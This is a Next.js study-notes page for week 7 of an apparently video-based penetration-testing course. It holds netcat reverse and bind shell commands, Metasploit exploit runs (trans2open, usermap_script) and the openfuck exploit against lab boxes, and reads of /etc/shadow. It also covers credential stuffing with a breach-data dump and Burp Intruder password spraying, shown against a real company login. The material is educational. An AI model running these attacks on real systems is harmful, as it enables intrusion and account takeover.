import Callout from "@/components/Callout";
import CodeBlock from "@/components/CodeBlock";
import Quiz from "@/components/Quiz";
import Sidebar from "@/components/Sidebar";
import TermCard from "@/components/TermCard";
import TopNav from "@/components/TopNav";
import VideoSection from "@/components/VideoSection";

const sidebarLinks = [
  { id: "overview", label: "Week 7 Overview" },
  { id: "housekeeping", label: "Housekeeping & Roadmap" },
  { id: "shells", label: "Shell Types: Reverse vs Bind" },
  { id: "payloads", label: "Staged vs Non-Staged" },
  { id: "bind-demo", label: "Bind Shell Demo (netcat)" },
  { id: "openfuck", label: "Exploit 1: Kioptrix + openfuck" },
  { id: "samba", label: "Exploit 2: Metasploit + Samba" },
  { id: "htb-lame", label: "HTB: Lame (full box)" },
  { id: "nothing", label: "When Nothing Is Exploitable" },
  { id: "breachparse", label: "Credential Stuffing + breachparse" },
  { id: "burp", label: "Burp Intruder Walkthrough" },
  { id: "spraying", label: "Password Spraying" },
  { id: "ama", label: "AMA Highlights" },
  { id: "quiz", label: "Quiz" },
];

const quizQuestions = [
  {
    q: "In a reverse shell, who connects to whom?",
    options: [
      "The attacker connects to a port open on the target",
      "The target connects back to a listener on the attacker's machine",
      "Both machines connect to a third server",
    ],
    answer: 1,
  },
  {
    q: "When is a bind shell often easier than a reverse shell?",
    options: [
      "When the target is on the same LAN",
      "When the attacker is behind a router/NAT and can't easily port-forward",
      "When the target has no open ports",
    ],
    answer: 1,
  },
  {
    q: "Staged vs non-staged payloads — which is bigger and sent all at once?",
    options: ["Staged", "Non-staged", "They are identical"],
    answer: 1,
  },
  {
    q: "In Metasploit payload names, forward slashes (/) vs underscores (_) indicate…",
    options: [
      "Staged vs non-staged payloads",
      "Linux vs Windows payloads",
      "TCP vs UDP payloads",
    ],
    answer: 0,
  },
  {
    q: "The openfuck exploit targets…",
    options: [
      "Apache mod_ssl/OpenSSL < 2.8.7 (e.g. Apache 1.3.20 on Red Hat 7.2)",
      "Samba 3.0.20 username map script",
      "vsftpd 2.3.4 backdoor",
    ],
    answer: 0,
  },
  {
    q: "The Samba 'username map script' module gives…",
    options: [
      "Authenticated access only",
      "Unauthenticated RCE via shell metacharacters in the username field",
      "Only a denial of service",
    ],
    answer: 1,
  },
  {
    q: "Credential stuffing means…",
    options: [
      "Guessing one common password across many users",
      "Injecting breached username/password pairs into login forms hoping they still work",
      "Cracking password hashes offline",
    ],
    answer: 1,
  },
  {
    q: "A Burp Intruder 'pitchfork' attack is used for…",
    options: [
      "One password tried against many users",
      "Many username/password pairs fired together (credential stuffing)",
      "Fuzzing random positions in a request",
    ],
    answer: 1,
  },
  {
    q: "Password spraying uses a Burp attack type called…",
    options: ["Battering ram", "Pitchfork", "Sniper"],
    answer: 2,
  },
  {
    q: "If you exploit a machine during a real pentest, you should…",
    options: [
      "Keep exploiting silently until the report is due",
      "Stop and alert the client/PM immediately, then continue only as instructed",
      "Delete the logs first",
    ],
    answer: 1,
  },
];

export default function PartSeven() {
  return (
    <div className="min-h-screen bg-bg">
      <TopNav subtitle="Part 7 · Shells, Payloads & Exploitation" />

      <div className="mx-auto flex max-w-7xl gap-10 px-4 py-10 md:px-8">
        <Sidebar links={sidebarLinks} />

        <main className="min-w-0 flex-1 max-w-3xl">
          {/* ============ OVERVIEW ============ */}
          <section id="overview" className="scroll-mt-24 mb-10">
            <p className="mb-3 inline-block rounded-full border border-accent/30 bg-accent/10 px-3 py-1 text-xs font-semibold text-accent">
              Part 7 · Study Notes
            </p>
            <h1 className="text-3xl md:text-4xl font-extrabold tracking-tight text-white">
              Shells, <span className="gradient-text">Payloads</span> &amp;
              Exploitation
            </h1>
            <p className="mt-4 max-w-2xl text-slate-300">
              Week 7 moves from <em>looking</em> to <em>breaking in</em>:
              shell types, staged vs non-staged payloads, two live Metasploit
              exploits, a full Hack The Box box (Lame), and what to do when
              there&apos;s nothing left to exploit — credential stuffing and
              password spraying. Each section below is a collapsible card
              synced to the video timestamp.
            </p>
            <Callout variant="ethics" title="Authorized targets only">
              Everything here runs against deliberately vulnerable practice
              targets — Kioptrix VMs and Hack The Box. On a real engagement,
              the moment you get a shell you <strong>stop and alert</strong>{" "}
              the client/PM, then continue only as instructed.
            </Callout>
          </section>

          {/* ============ HOUSEKEEPING ============ */}
          <VideoSection
            id="housekeeping"
            time="0:44 – 5:41"
            title="Housekeeping, 'Keys to the Castle' & What's Next"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                <strong className="text-white">Humble brags (0:44–1:57):</strong>{" "}
                attendance badge, speaker badge for Carolina Con, and a black
                badge for winning the wireless CTF.
              </p>
              <p>
                <strong className="text-white">Merch (1:57–2:46):</strong> a
                &quot;heat-sensitive&quot; mug with the instructor&apos;s face —
                last merch drop, no more after this.
              </p>
              <p>
                <strong className="text-white">Keys to the castle (2:46–3:56):</strong>{" "}
                After tonight you&apos;ve covered everything needed to exploit
                a machine on an external network — not every tool, but the{" "}
                <em>methodology</em>: enumeration, research, finding the right
                tools, confirming exploitability. Time to practice: easy
                Hack The Box and VulnHub boxes. You&apos;re already pulling
                &quot;insta-win&quot; roots.
              </p>
              <p>
                <strong className="text-white">What&apos;s next (3:56–5:35):</strong>{" "}
                No traditional CTF-style privilege escalation — that&apos;s not
                realistic. Instead: build an <strong>Active Directory lab</strong>{" "}
                (Windows Server 2016 trial + Windows 7 victim + Kali attacker,
                three-system setup), set up AD vulnerabilities, exploit them
                from the internal side, then cover the <strong>blue side</strong>{" "}
                — patch what you found so you can talk to a blue teamer
                (&quot;here&apos;s the issue, here&apos;s the fix&quot;). AD is
                where privilege escalation actually lives.
              </p>
            </div>
          </VideoSection>

          {/* ============ SHELLS ============ */}
          <VideoSection
            id="shells"
            time="5:41 – 9:39"
            title="Shell Types: Reverse vs Bind + Payload Basics"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                <strong className="text-white">Netcat (nc)</strong> is just a
                port listener or port connector — you decide which by how you
                invoke it.
              </p>
              <div className="grid gap-3 sm:grid-cols-2">
                <TermCard
                  term="Reverse shell"
                  pro="Most common"
                  kid="The victim connects back to a listener on YOUR machine."
                  example="Attacker: nc -lvnp 4444 — victim's shellcode dials out to attacker:4444"
                />
                <TermCard
                  term="Bind shell"
                  pro="The opposite"
                  kid="The exploit opens a malicious port ON the target; you connect to it directly."
                  example="Target listens on 4445 — attacker runs: nc <target-ip> 4445"
                />
              </div>
              <p>
                <strong className="text-white">When bind wins (7:40–8:28):</strong>{" "}
                External pentest where the target must reach you over the
                internet — a reverse shell needs a port-forward on your router,
                while a bind shell is a direct connect. Also, reverse shells
                sometimes just don&apos;t work.
              </p>
              <p>
                <strong className="text-white">Listener ports:</strong> 4444 is
                classic (Metasploit default), but AVs/firewalls flag it — use{" "}
                <code className="text-accent">443</code> or{" "}
                <code className="text-accent">80</code> to blend in.
              </p>
            </div>
          </VideoSection>

          {/* ============ PAYLOADS ============ */}
          <VideoSection
            id="payloads"
            time="8:28 – 9:39"
            title="Staged vs Non-Staged Payloads"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                <strong className="text-white">Non-staged</strong> payloads send
                the entire shellcode in one shot — bigger, and the size can
                cause the exploit to fail.
              </p>
              <p>
                <strong className="text-white">Staged</strong> payloads send the
                payload in stages — smaller pieces, but can be less stable.
              </p>
              <CodeBlock
                label="msfvenom naming — slash vs underscore"
                code={`# STAGED (has /):     windows/x64/meterpreter/reverse_tcp\n# NON-STAGED (has _):   windows/x86/shell_reverse_tcp`}
              />
              <Callout variant="tip" title="Demo foreshadowing">
                Tonight&apos;s Samba exploit will fail with the default staged
                payload — switching to a non-staged one gets the shell (see the
                Metasploit section, ~30:12).
              </Callout>
            </div>
          </VideoSection>

          {/* ============ BIND DEMO ============ */}
          <VideoSection
            id="bind-demo"
            time="9:39 – 12:50"
            title="Bind Shell Demo with netcat"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                Setup: pretend the victim was exploited and its shellcode opened
                port <code className="text-accent">4445</code> (a bash shell
                waits for a connection).
              </p>
              <CodeBlock
                label="Attacker side"
                code={`nc <victim-ip> 4445        # connect to the bind shell\nwhoami                     # verify you're in\npwd                        # see where you landed\nhostname                   # confirm the box`}
              />
              <CodeBlock
                label="Listening side (reverse shell setup)"
                code={`nc -lvnp 4444               # listen for a reverse connection`}
              />
              <p>
                In the demo the attacker connected to <code>…129</code> on
                port 4445, got a shell, ran <code>whoami</code> (root),{" "}
                <code>pwd</code>, and <code>hostname</code> → Kali. Memorize
                this syntax — you&apos;ll spin up listeners constantly in CTFs
                and OSCP.
              </p>
            </div>
          </VideoSection>

          {/* ============ OPENFUCK ============ */}
          <VideoSection
            id="openfuck"
            time="13:00 – 24:49"
            title="Exploit 1: Kioptrix Level 1 — Apache mod_ssl (openfuck)"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                Recap of last week&apos;s scan: <strong>Apache 1.3.20</strong>{" "}
                with <strong>mod_ssl/OpenSSL &lt; 2.8.7</strong> kept showing
                up (local buffer overflow, DoS) — matched against{" "}
                <strong>Red Hat 7.2</strong>. The target: Kioptrix Level 1.
              </p>
              <p>
                <strong className="text-white">Step 1 — Research (15:01–17:19):</strong>{" "}
                Google &quot;Apache 1.3.20 exploit&quot;, verify the
                mod_ssl/OpenSSL version condition, read the Exploit-DB page —
                sometimes it gives compile instructions, sometimes not. There
                were two offsets listed (1 and 2) depending on the return
                address/OS build — try them in order.
              </p>
              <p>
                <strong className="text-white">Step 2 — Get &amp; compile
                openfuck (17:19–19:48):</strong>
              </p>
              <CodeBlock
                label="Terminal"
                code={`mkdir kio2 && cd kio2\ngit clone <openfuck/openluck repo URL>\ncd openluck\nsudo apt install libssl-dev        # dependency from the instructions\nls                                  # openfuck.c + readme\ngcc -o open openfuck.c -lcrypto     # compile → 'open' binary (green = executable)`}
              />
              <p>
                <strong className="text-white">Step 3 — Run it (19:57–21:38):</strong>{" "}
                <code>./open</code> alone prints usage — target box, port,
                <code>-c</code> = number of open connections (use 40–50). Two
                offsets were listed; the working one was <code>0x6b</code>.
              </p>
              <CodeBlock
                label="Terminal"
                code={`./open <kioptrix-ip> 0x6b 40 -c 40`}
              />
              <p>
                Result: <strong>root shell on Kioptrix Level 1</strong>. 🎉
              </p>
              <p>
                <strong className="text-white">First post-ex enumeration
                (21:50–24:49):</strong>
              </p>
              <ul className="list-disc space-y-1.5 pl-5">
                <li>
                  <code className="text-accent">whoami</code>,{" "}
                  <code className="text-accent">pwd</code> — landed in{" "}
                  <code>/tmp</code>; check you can navigate.
                </li>
                <li>
                  Networking recon: <code>arp -a</code>,{" "}
                  <code>route</code>, <code>netstat</code> — looking for{" "}
                  <strong>other NICs / dual-homed</strong> access to new
                  subnets. (On this box <code>arp</code>/<code>route</code>{" "}
                  weren&apos;t installed — try <code>sudo -l</code> to see
                  what you can run.)
                </li>
                <li>
                  <strong>The crown jewels:</strong>{" "}
                  <code>cat /etc/passwd</code> and{" "}
                  <code>cat /etc/shadow</code> — dump all user hashes
                  (root, john, harold…).
                </li>
                <li>
                  Combine passwd + shadow with <code>unshadow</code>, then
                  crack with <strong>John the Ripper</strong> or{" "}
                  <strong>Hashcat</strong> (there&apos;s a dedicated YouTube
                  video on Linux hash cracking).
                </li>
              </ul>
            </div>
          </VideoSection>

          {/* ============ SAMBA ============ */}
          <VideoSection
            id="samba"
            time="24:49 – 36:10"
            title="Exploit 2: Metasploit — Samba trans2open"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                Back to Kioptrix&apos;s <strong>SMB</strong> finding from last
                week. Module types recap:{" "}
                <code className="text-accent">auxiliary</code> (scan/info),{" "}
                <code className="text-accent">exploit</code>,{" "}
                <code className="text-accent">post</code>.
              </p>
              <CodeBlock
                label="msfconsole"
                code={`msfconsole\nsearch smb_version\nuse auxiliary/scanner/smb/smb_version\ninfo            # read description + required options\noptions\nset RHOSTS 192.168.20.130\nrun             # → Samba 2.2.1a detected`}
              />
              <p>
                <strong className="text-white">Vuln research (27:16–29:01):</strong>{" "}
                Google the Samba version + &quot;exploit&quot; — Exploit-DB
                results include Rapid7 links that map to Metasploit modules.
                Searching <code>trans2open</code> found it: buffer overflow in
                Samba <strong>2.2.1–2.2.8</strong> on x86 Linux without
                non-executable stack — matches Red Hat 7.2.
              </p>
              <CodeBlock
                label="msfconsole"
                code={`use exploit/linux/samba/trans2open\ninfo            # verify conditions before firing\nset RHOSTS 192.168.20.130\nrun`}
              />
              <p>
                <strong className="text-white">Payload debugging (30:12–33:26):</strong>{" "}
                A session opened then <strong>died instantly</strong> — classic
                payload problem. <code>options</code> now shows payload
                settings. Default was a staged <code>interpreter/reverse_tcp</code>{" "}
                — switched to bind, didn&apos;t work either; tried non-staged
                and got a shell. Final working payload:{" "}
                <code className="text-accent">linux/x86/shell/reverse_tcp</code>{" "}
                (non-staged). Result: <code>whoami</code> → root.{" "}
                <strong>Gotcha:</strong> setting a new payload can erase
                previously-set options — always re-check <code>options</code>.
              </p>
              <Callout variant="warn" title="On a real report">
                Kioptrix also showed a default web page, header disclosure,
                404 disclosure, and weak ciphers — all reportable. On a real
                assessment, a successful exploit = <strong>immediate stop &amp;
                alert</strong> to the IT/project manager before continuing.
              </Callout>
            </div>
          </VideoSection>

          {/* ============ HTB LAME ============ */}
          <VideoSection
            id="htb-lame"
            time="36:22 – 56:56"
            title="Hack The Box: Lame (boot-to-root)"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                Connect OpenVPN, target at <code className="text-accent">10.10.10.3</code>.
                (Box was mid-reset — if it feels down, hit reset in the HTB
                panel.)
              </p>
              <CodeBlock label="Recon" code={`nmap -p- 10.10.10.3   # or the standard sweep`} />
              <p>
                Open ports: <strong>21 FTP</strong> (anonymous login allowed),{" "}
                <strong>22 SSH</strong>, <strong>139/445 SMB</strong>, and{" "}
                <strong>3632</strong> (never seen before — noted).
              </p>
              <p>
                <strong className="text-white">Enumeration order (45:17–50:09):</strong>
              </p>
              <ul className="list-disc space-y-1.5 pl-5">
                <li>
                  <strong>FTP first</strong> — logged in as{" "}
                  <code>anonymous</code>/<code>anonymous</code>: directory was
                  empty but <code>PUT</code> (upload) works. Anonymous FTP is a
                  finding, but without a way to execute an uploaded file it
                  may not be worth time — unless you can social-engineer a
                  user to open it.
                </li>
                <li>
                  <strong>vsftpd 2.3.4</strong> — has a famous malicious
                  backdoor RCE… but this one was patched. Still worth trying
                  once — &quot;spray and pray.&quot;
                </li>
                <li>
                  <strong>SMB 3.0.20</strong> — copied the version, Googled
                  it + &quot;exploit&quot; → Rapid7 module{" "}
                  <code className="text-accent">username map script</code>:
                  unauthenticated RCE via shell metacharacters in the username
                  field (affects Samba 3.0.20–3.0.25 RC3).
                </li>
              </ul>
              <CodeBlock
                label="msfconsole — the money shot"
                code={`msfconsole\nsearch usermap        # found it (notes save the day!)\nuse exploit/linux/samba/usermap_script\nset RHOSTS 10.10.10.3\nrun                  # → root shell on 'lame'`}
              />
              <p>
                Post-ex: <code>whoami</code> → root, <code>hostname</code> →
                lame, <code>cat /etc/shadow</code> for hashes, then the usual{" "}
                <code>arp -a</code> / <code>route</code> / <code>netstat</code>{" "}
                networking recon and a hunt for interesting files.
                <strong> Key lesson:</strong> be as meticulous inside as
                outside — enumeration doesn&apos;t stop at the shell.
              </p>
            </div>
          </VideoSection>

          {/* ============ NOTHING TO EXPLOIT ============ */}
          <VideoSection
            id="nothing"
            time="57:05 – 1:08:47"
            title="When There's Nothing to Exploit"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                External pentest engagements often <strong>forbid social
                engineering</strong> — no calling the help desk for a password
                reset. Scope types vary: some allow SE, some are SE-only.
                Humans are the weakest link, but when scope says no, you need
                technical paths.
              </p>
              <p>
                The go-to techniques when the network is patched and nothing
                gives RCE: <strong>credential stuffing</strong> and{" "}
                <strong>password spraying</strong> — attacking the human
                element without touching them.
              </p>
              <div className="grid gap-3 sm:grid-cols-2">
                <TermCard
                  term="Credential stuffing"
                  kid="Take breached username:password pairs and fire them at the target's own login — people reuse passwords."
                  example="joe:password123 from a LinkedIn breach → try on client portal"
                />
                <TermCard
                  term="Password spraying"
                  kid="Hold ONE common password constant, spray it across MANY usernames — dodges per-account lockouts."
                  example="Winter2019! tried against every @company.com account"
                />
              </div>
            </div>
          </VideoSection>

          {/* ============ BREACHPARSE ============ */}
          <VideoSection
            id="breachparse"
            time="1:01:36 – 1:08:47"
            title="breachparse — Mining Breach Data"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                <strong className="text-white">The tool:</strong> breachparse
                (GitHub) searches a ~1.4 billion cleartext password compilation
                (a ~44 GB torrent/magnet you download once) and outputs matches
                for whatever you specify. Version 3 added a configurable breach
                data path.
              </p>
              <CodeBlock
                label="Usage"
                code={`./breachparse @tesla.com tesla.txt\n# searches for @tesla.com across all files → writes results`}>
              </CodeBlock>
              <p>
                <strong className="text-white">Outputs (1:02:28–1:03:41):</strong>{" "}
                creates <code>tesla-master.txt</code> (user:pass pairs),{" "}
                <code>tesla-users.txt</code>, <code>tesla-passwords.txt</code>{" "}
                — pre-split so you don&apos;t need <code>awk -F:</code>.
                Includes a progress bar.
              </p>
              <p>
                <strong className="text-white">What the data reveals
                (1:03:49–1:05:44):</strong>
              </p>
              <ul className="list-disc space-y-1.5 pl-5">
                <li>
                  <strong>Username patterns</strong> — first.last@, first@,
                  first-initial+last@ (e.g. Tesla mostly first.last).
                </li>
                <li>
                  <strong>Password patterns &amp; rotation habits</strong> — e.g.
                  same password with letter-case rotated → brute-forceable in a
                  small keyspace if rotation is lazy.
                </li>
                <li>
                  <strong>Repeat offenders</strong> — same user appearing
                  multiple times across breaches.
                </li>
              </ul>
              <p>
                <strong className="text-white">Advanced trick (1:05:44–1:07:48):</strong>{" "}
                Take a unique-looking cleartext password (e.g. a patterned
                one), re-hash it into 4–5 common hash formats, run it through
                paid hash-correlation services (like unhashed.com) to tie it
                back to <em>other</em> email addresses — maps a person&apos;s
                footprint across sites. Search the cleartext string itself
                against the dump (without @domain) to find the same password
                on other accounts.
              </p>
              <Callout variant="info" title="Why it matters">
                This is how the instructor broke into an assessment with
                literally nothing else to work with. Breach data + lazy
                password habits = easy wins.
              </Callout>
            </div>
          </VideoSection>

          {/* ============ BURP ============ */}
          <VideoSection
            id="burp"
            time="1:08:47 – 1:21:26"
            title="Burp Suite Intruder — Credential Stuffing Demo"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                Target: Tesla SSO login — Tesla runs a public bug bounty
                program, so it&apos;s authorized scope. (Community edition
                disables some Intruder features — still usable for learning.)
              </p>
              <p>
                <strong className="text-white">Proxy setup (1:12:01–1:14:31):</strong>{" "}
                Use FoxyProxy, or manual: Firefox → Settings → Network Proxy →
                Manual → <code>127.0.0.1:8080</code> for all protocols. First
                visit triggers Burp&apos;s CA cert — visit{" "}
                <code>http://burp</code> or <code>burpsuite</code> and import
                the cert, otherwise you get SSL errors.
              </p>
              <CodeBlock
                label="Intruder steps"
                code={`1. Browse to login, intercept ON → capture the POST (email + password + CSRF token + cookies)\n2. Send to Intruder (Ctrl+I)\n3. Clear all § positions except email and password → Add both\n4. Attack type: Pitchfork (pairs fire together)\n5. Payload set 1 = emails list, payload set 2 = passwords list\n6. Start attack`}>
              </CodeBlock>
              <p>
                <strong className="text-white">Reading results (1:17:30–1:21:26):</strong>{" "}
                Watch <strong>response length</strong> — rejects clustered
                ~8500–8600 bytes; one outlier at ~7100 stood out. Rendered the
                response: generic &quot;cannot sign in with the information
                provided&quot; — <strong>no username enumeration</strong>{" "}
                (good defense; some sites reveal &quot;wrong password&quot; =
                valid user). The oddball turned out to be an invalid session,
                not a win.
              </p>
              <p>
                <strong className="text-white">Pro tip — the grep flag:</strong>{" "}
                Once you know what a normal rejection looks like, set Grep
                Match in Intruder options on that string — Burp flags
                non-matching (interesting) responses automatically.
              </p>
            </div>
          </VideoSection>

          {/* ============ SPRAYING ============ */}
          <VideoSection
            id="spraying"
            time="1:21:26 – 1:25:30"
            title="Password Spraying"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <p>
                When credential stuffing fails but you know valid usernames
                exist (or just have the user list), switch attacks:{" "}
                <strong>spray and pray</strong> — one password, many users.
              </p>
              <CodeBlock
                label="Burp Intruder — Sniper attack"
                code={`Positions: keep ONLY the email field marked (§)\nPassword: hardcode a common one, e.g. Winter2019!\nOther candidates: Password1, Spring2019!, <Company>123\nAttack type: Sniper → one payload set = all emails`}>
              </CodeBlock>
              <p>
                Observed live: ~11 requests went through (~8500-byte
                responses), then responses dropped to ~6500 bytes for a
                minute — <strong>rate limiting / temporary IP block</strong>,
                then it recovered. Real-world spraying must be slow and
                throttled to avoid lockouts and WAF bans.
              </p>
              <p>
                This exact technique was used to breach a VPN in the
                instructor&apos;s Carolina Con talk. Credential stuffing +
                spraying + gathered intel = a way in when there was
                previously no way.
              </p>
            </div>
          </VideoSection>

          {/* ============ AMA ============ */}
          <VideoSection
            id="ama"
            time="1:25:47 – end"
            title="AMA Highlights"
          >
            <div className="space-y-3 text-sm leading-relaxed text-slate-300">
              <ul className="list-disc space-y-1.5 pl-5">
                <li>
                  <strong>Synack</strong> (private bug bounty): apply with a
                  resume → written assessment → practical assessment →
                  interview → background check. Less crowded than public
                  platforms. Must complete one assessment per type (web app,
                  host/network, mobile, hardware…). Instructor has host +
                  web app done.
                </li>
                <li>
                  <strong>Note-taking:</strong> uses{" "}
                  <strong>Keep</strong> — every chapter → subchapter →
                  sub-subchapter → exercises → machines. CherryTree is the
                  alternative. Detailed notes = better retention.
                </li>
                <li>
                  <strong>Training plan:</strong> finish INE eLearnSecurity
                  Web Penetration Testing Extreme, pair it with HTB Offshore
                  for advanced Active Directory.
                </li>
                <li>
                  <strong>Practice philosophy:</strong> less CTF, more
                  real-world (Synack, HTB) — realistic and can pay. Likes
                  wireless (won the wireless CTF black badge).
                </li>
              </ul>
            </div>
          </VideoSection>

          {/* ============ QUIZ ============ */}
          <section id="quiz" className="scroll-mt-24">
            <h2 className="mb-6 text-2xl font-bold text-white">
              Week 7 <span className="gradient-text">Quiz</span>
            </h2>
            <Quiz questions={quizQuestions} />
          </section>
        </main>
      </div>
    </div>
  );
}
